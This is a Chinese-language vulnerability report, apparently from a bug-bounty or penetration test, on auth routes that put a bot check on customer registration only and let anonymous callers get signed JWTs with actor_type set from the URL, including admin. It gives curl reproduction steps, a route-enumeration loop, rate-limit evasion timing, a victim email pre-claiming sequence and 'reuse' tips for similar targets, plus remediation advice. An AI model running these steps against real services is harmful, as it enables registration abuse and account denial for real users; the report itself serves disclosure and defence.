# aiprimego `/auth/{actorType}/emailpass/register`：bot check 守卫单点悬挂 + actor_type 由 URL 路径自选

## 一、一句话结论

Turnstile bot check **只挂在 `/auth/customer/emailpass/register` 一条路由**上。同前缀的
`/auth/{login,user,member,seller,identity,vendor,admin}/emailpass/register` 七条注册路由
**零验证码、零邮箱验证**即返回 `200` 并签发**合法的 HS256 JWT**，且 payload 里的
`actor_type` **完全等于 URL 路径段**（含 `actor_type=admin`）。

同一张 `auth_identity` 表被所有 actorType 共用，因此 `actor_type` 可由调用方任意指定；
又因 `customer` 是唯一挂了守卫的注册口，匿名者可**先**用无守卫的路由把受害者邮箱的 identity 占掉并设好口令，
使受害者永远无法完成合法注册（身份预占 / 注册阻断）。

## 二、前置条件

- 无需任何账号、Cookie、Turnstile token。
- 能直连 API 边缘（本例 Cloudflare 前置，**不需要**特殊网络；`curl --noproxy '*'` 直连即可）。
- 限速：`/auth/*` 下各 actorType **共用同一 IP 桶**，实测 **≥4s/请求** 稳定零 429；突发 10~12 次开始 429。
- 目标为 Medusa 风格多 actorType 认证（`/auth/{actorType}/emailpass/{register,login?}`，JWT payload 含
  `actor_id / actor_type / auth_identity_id / auth_provider / mfa_enabled`）。其它框架只要"每个角色一条注册路由"就值得照此扫一遍。

## 三、复现

```bash
API=https://<api-host>
J='Content-Type: application/json'
```

### 1) 基线：customer 这条确实挂了守卫（且守卫在 handler 之前）

```bash
curl -sS --noproxy '*' -X POST "$API/auth/customer/emailpass/register" -H "$J" \
  -d '{"email":"p1customer@example.com","password":"<REDACTED>"}'
```
```http
HTTP/2 403
{"type":"not_allowed","message":"Please complete the bot check and try again."}
```
加强对照：body 传 `{}` 与**完全不传 body** 同样 403 —— 说明守卫在 handler 之前，
不是「先解析 body 再校验」（若返回 400 body 校验错，则结论形态要改写）。

### 2) 核心：admin actorType 的注册路由没有任何守卫

```bash
curl -sS --noproxy '*' -X POST "$API/auth/admin/emailpass/register" -H "$J" \
  -d '{"email":"p1admin@example.com","password":"<REDACTED>"}'
```
```http
HTTP/2 200
{"token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJhY3Rvcl9pZCI6IiIsImFjdG9yX3R5cGUiOiJhZG1pbiIsImF1dGhfaWRlbnRpdHlfaWQiOiJhdXRoaWRfMDFNNzE2V01EV0ZLUUI2NVkyQ1NKNVRaUzkiLCJhdXRoX3Byb3ZpZGVyIjoiZW1haWxwYXNzIiwibWZhX2VuYWJsZWQiOmZhbHNlLCJtZmFfY2hhbGxlbmdlX2NvbXBsZXRlZF9hdCI6bnVsbCwiYXBwX21ldGFkYXRhIjp7fSwidXNlcl9tZXRhZGF0YSI6e30sImlhdCI6MTc5NDI2MzQxMywiZXhwIjoxNzk0MzQ5ODEzfQ...}
```
解 payload（无需密钥）：
```json
{"actor_id":"","actor_type":"admin","auth_identity_id":"authid_01M716WMDWFKQB65Y2CSJ5TZS9",
 "auth_provider":"emailpass","mfa_enabled":false,"mfa_challenge_completed_at":null,
 "app_metadata":{},"user_metadata":{},"iat":1794263413,"exp":1794349813}
```
token 由服务端真实签发（HS256，407B），不是本地伪造。

### 3) 七条路由全扫（同一时刻、同一 body、同一 IP）

```bash
for a in login user member seller identity vendor admin; do
  printf '%-9s ' "$a"
  curl -sS --noproxy '*' -o /tmp/r_$a -w '%{http_code} %{size_download}\n' \
    -X POST "$API/auth/$a/emailpass/register" -H "$J" \
    -d "{\"email\":\"p1$a@example.com\",\"password\":\"<REDACTED>\"}"
done
```
结果（逐条）：

| 路径段 | 状态 | token 长度 | payload.actor_type |
|---|---|---|---|
| customer | **403** bot check | – | – |
| user | 200 | ~407 | user |
| member | 200 | ~407 | member |
| seller | 200 | ~408 | seller |
| identity | 200 | ~411 | identity |
| vendor | 200 | 408 | vendor |
| admin | 200 | 407 | admin |
| login | 200 | 407 | login |

### 4) 判 actor_type 由 URL 决定（不是服务端降级）

用 `/auth/login/emailpass/register` 建出 `authid_01M7174EEV7VS2XQG0XJ8XDM7Z`，
再用**同 email / 同 password** 打另一个 actorType：

```bash
curl -sS --noproxy '*' -X POST "$API/auth/customer/emailpass" -H "$J" \
  -d '{"email":"p4@example.com","password":"<REDACTED>"}'
```
```json
{"actor_id":"","actor_type":"customer","auth_identity_id":"authid_01M7174EEV7VS2XQG0XJ8XDM7Z"}
```
**同一 identity，actor_type 随 URL 变** ⇒ 角色由调用方路径自选，服务端不做角色绑定。

### 5) bot check 是真实服务端校验（排除"假门 / 被 WAF 统一拦"）

```bash
curl -sS --noproxy '*' -X POST "$API/auth/customer/emailpass/register" -H "$J" \
  -H 'x-turnstile-token: XXXX.DUMMY.TOKEN.XXXX' \
  -d '{"email":"p1c2@example.com","password":"<REDACTED>"}'
```
```http
HTTP/2 403
{"type":"not_allowed","message":"Bot check failed. Refresh the page and try again."}
```
文案从 `Please complete the bot check` **跃迁**为 `Bot check failed` ⇒ 服务端确实读取该头并送 Turnstile 校验。
对照：`cf-turnstile-response` 头名、body 内 `turnstile_token` 字段均**不被识别**（仍回 `Please complete`）。

### 6) 身份预占（跨 actorType 共享 identity 表 + 唯一合法通道被守卫堵住）

```bash
# 先用无守卫的路由占掉受害者邮箱
curl -sS --noproxy '*' -X POST "$API/auth/login/emailpass/register" -H "$J" \
  -d '{"email":"victim@example.com","password":"<REDACTED>"}'      # → 200，identity 建立
# 受害者自己走唯一合法的 customer 注册通道
curl -sS --noproxy '*' -X POST "$API/auth/customer/emailpass/register" -H "$J" \
  -d '{"email":"victim@example.com","password":"<REDACTED>"}'      # → 403 bot check
```
受害者既过不了 Turnstile，其邮箱对应的 identity 又已被他人设好口令。

## 四、判据（四条同时成立才判成立）

| # | 观测 | 含义 |
|---|---|---|
| a | customer 注册（含空 body）→ 403 `Please complete the bot check` | 守卫在 handler 之前，且只此一条 |
| b | admin/vendor/login/... 注册 → **200 + token**，payload `actor_type` **等于路径段** | 守卫缺失 + 角色自选 |
| c | 同一 `auth_identity_id` 换 URL 路径能签出不同 `actor_type` | 角色不绑定身份，服务端不降级 |
| d | 伪造 token 打 customer 注册 → 文案变 `Bot check failed` | 守卫是真校验，不是假门/被墙 |

## 五、危害上限（诚实边界：**未取得权限提升**）

用 `actor_type=admin` 的 token 打管理面：

```
GET /admin/orders                     → 401 {"message":"Unauthorized"}
GET /admin/stores | /admin/users      → 401
GET /admin/digital-codes | /admin/sellers | /admin/invites → 401
GET /admin/publishable-api-keys       → 401
POST /admin/invites/accept?token=abc  → 401
GET /admin/feature-flags              → 200（该端点匿名亦 200，无增量）
```
vendor token 打 `/vendor/sellers`、`/vendor/products` → 401；
customer actor token 打 `/store/*` → `400 {"type":"not_allowed","message":"Publishable API key required..."}`；
`POST /auth/session`（admin token）→ 200 `{"user":{"actor_type":"admin","actor_id":""...}}`（identity 进 `connect.sid`，actor 仍空）。

⇒ 授权层按 **`actor_id` 非空 + 库中真实 actor 记录** 判定，光有 `actor_type=admin` 的**空 actor** token 进不去 `/admin`。
**因此本条定级 medium，不是"一步变 admin"。**
但「任意匿名者可取得 actor_type=admin 的合法签名 JWT」这件事本身是现成跳板：
任何按 `actor_type`（而非 `actor_id`）判权的下游服务、新上线接口、或只解 payload 做前端菜单控制的面都会直接被打穿；
它也构成了对身份体系的可信度污染（可用于社工/伪造"我是平台管理员"的凭据）。

## 六、已排除的假设（阴性，别重复踩）

- **register 不覆盖已有口令**：
  `/auth/login/emailpass/register` (E, pw=A) → 200 后，
  `/auth/user/emailpass/register` (E, pw=B) → **401 `Identity with email already exists`**；
  登录对照 `/auth/user/emailpass` (E,A) → 200、(E,B) → 401 `Invalid email or password`。
  ⇒ 不能靠改打另一个 actorType 去重置既有账号口令。
- `cf-turnstile-response` 头 / body 内 `turnstile_token` 不是本实现识别的字段名（识别的是 `x-turnstile-token`）。
- `/admin/feature-flags` 的 200 是既有匿名面，不能当作 admin token 生效的证据。

## 七、证伪条件

任一成立则本判断不成立：
1. `/auth/admin/emailpass/register` 或 `/auth/vendor/emailpass/register` 返回 404/401/403（路由不存在或受守卫）；
2. 这些 token 的 payload `actor_type` 被服务端强制降级为 user/customer（角色不由 URL 决定）；
3. `/auth/customer/emailpass/register` 空 body 返回 400 而非 403（守卫不在 handler 之前）。

三项实测均为反向，故成立。

## 八、修复建议

1. bot check 守卫改为**按前缀/路由组**统一前置（`/auth/*/emailpass/register` 全部覆盖），而不是逐条挂 —— 单点悬挂必漏。
2. `actor_type` **不得来自 URL 路径**：在服务端由路由组绑定的白名单映射决定，且注册时按业务角色收紧
   （`admin`/`vendor`/`seller` 类注册应走邀请/审批，不允许匿名自助创建 identity 后自由签角色）。
3. 注册前先校验该 email 的 identity 是否存在且是否已完成对应 actorType 的绑定，避免跨 actorType 抢占同一 identity。
4. 授权侧继续坚持 `actor_id` + 数据库真实 actor 记录双校验（这一点当前有效，是本条没有升级为 critical 的唯一原因）。

## 九、复用提示（同类目标怎么套）

- 指纹：`/auth/<任意段>/emailpass/register` 返回 `{"token":"eyJ..."}`，payload 含 `actor_type` / `auth_identity_id`。
- 打法：**枚举路径段 × 注册/登录，逐个看状态码与 payload.actor_type 是否等于路径段**；先打一条已知有验证码的路由作基线。
- 判据只有一个字：**状态码 200 + payload.actor_type == 路径段**。
- 一定要做的收尾：拿该 token 打对应角色的真实业务接口，用 401/200 判定是"只是拿到票"还是"真的能进门"——二者定级差一个数量级。